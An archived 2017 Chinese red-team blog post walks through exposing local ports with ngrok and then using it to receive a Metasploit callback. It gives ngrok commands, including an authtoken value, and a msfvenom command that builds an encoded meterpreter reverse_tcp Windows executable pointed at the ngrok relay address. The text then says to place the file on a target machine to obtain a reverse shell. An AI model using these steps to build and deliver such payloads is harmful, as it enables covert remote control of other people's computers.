---
title: Ngrok&MSF(内网穿)
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/ngrok.html
published_at: '2017-05-30'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Metasploit
summary: 少宇师傅前阵子发了一篇ngrok的文章，由于没时间 ，也没去测试，现在正好有时间过来测试下。 www.github.com/jas502n 感谢少宇师傅的耐心教导。 ngrok 是一个反向代理，通过在公共的端点和本地运行的 Web
  服务器之间建立一个安全的通道。ngrok 可捕获和分析所有通道上的流量，便于后期分析和重...
license: 版权归原作者所有
content_hash: sha256:5b4604762298e1f24e65b79c1c9cd3987c04778fd0c1d2928a558432187f6e7d
---

> **原文标题**：Ngrok&MSF(内网穿)
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/ngrok.html>
> **发布日期**：2017-05-30 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/5049644-hacker-computer-hacking.jpg)

## 视频演示：

## 实例讲解

## 0x00.

少宇师傅前阵子发了一篇ngrok的文章，由于没时间 ，也没去测试，现在正好有时间过来测试下。
[www.github.com/jas502n](http://www.github.com/jas502n)
感谢少宇师傅的耐心教导。
&nbsp;
 ngrok 是一个反向代理，通过在公共的端点和本地运行的 Web 服务器之间建立一个安全的通道。ngrok 可捕获和分析所有通道上的流量，便于后期分析和重放.
Ngrok的下载地址:<https://ngrok.com/download>
下面以我的Mac os X 为例子，下载ngrok。
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496151747254.jpg)

&nbsp;
解压后得出，ngrok包
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496151934414.jpg)

&nbsp;

## 0X01.

我选择将ngrok复制到/bin
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496152066374.jpg)

&nbsp;

## 0X02.HTTP

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496152312190.jpg)

&nbsp;

## 1.安装你的token

&nbsp;

```
ngrok  authtoken  6RBm_2CfWq3xAJ3XVK
```

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496152403046.jpg)

&nbsp;
根据官方文档 使用http的时候 使用ngrok http 80(将本地80端口映射到ngrok外网)，比如我们本机开启了80端口（apache）需要映射到外网。

开启XAMPP apache服务 80端口
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496153564256.jpg)

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496153547966.jpg)

&nbsp;
本机中的localhost

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496153815620.jpg)

&nbsp;
图中可以看到，已将本机的80端口映射到 ngrok.io中

```
ngrok http 80
```

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/0747E02D-A926-41A2-9CB4-BA2A3891F09D.png)

&nbsp;
我们可以来验证下： [http://xxxx571a.ngrok.io](http://xxxx571a.ngrok.io/) 中是否有映射。
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/AAC3906C-F13E-4D13-9ADB-E20DFFDF0626.png)

&nbsp;
打开web 控制台，可以查看状态
<http://127.0.0.1:4040/inspect/http>

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496154262914.jpg)

&nbsp;
&nbsp;

## 0x03 TCP

&nbsp;
配置完了Ngrok 上个试了下http，我再来试试TCP
&nbsp;
我们使用 ngrok 帮助参数 tcp

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496154592299.jpg)

&nbsp;
ngrok tcp 2222 将本机的2222映射到ngrok的外网中。

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496154448600.jpg)

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496154532851.jpg)

&nbsp;

## 0x04 Metasploit

配置msf马
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/24086F68-D41C-4AFD-98D1-158B33B269DB.png)

&nbsp;

```
msfvenom -p windows/meterpreter/reverse_tcp -e x86/shikata_ga_nai -i 5 -b ‘\x00’ LHOST=52.15.xxx.xx(ip填写对应的ngrok对应的ip)  LPORT=1629x(端口填写对应的ngrok的映射的端口)  -f exe > demon.exe
```

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496157985712.jpg)

&nbsp;
放入目标机子上得到反弹
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/96D47762-CF00-478F-BD1B-42A1009F6D34.png)
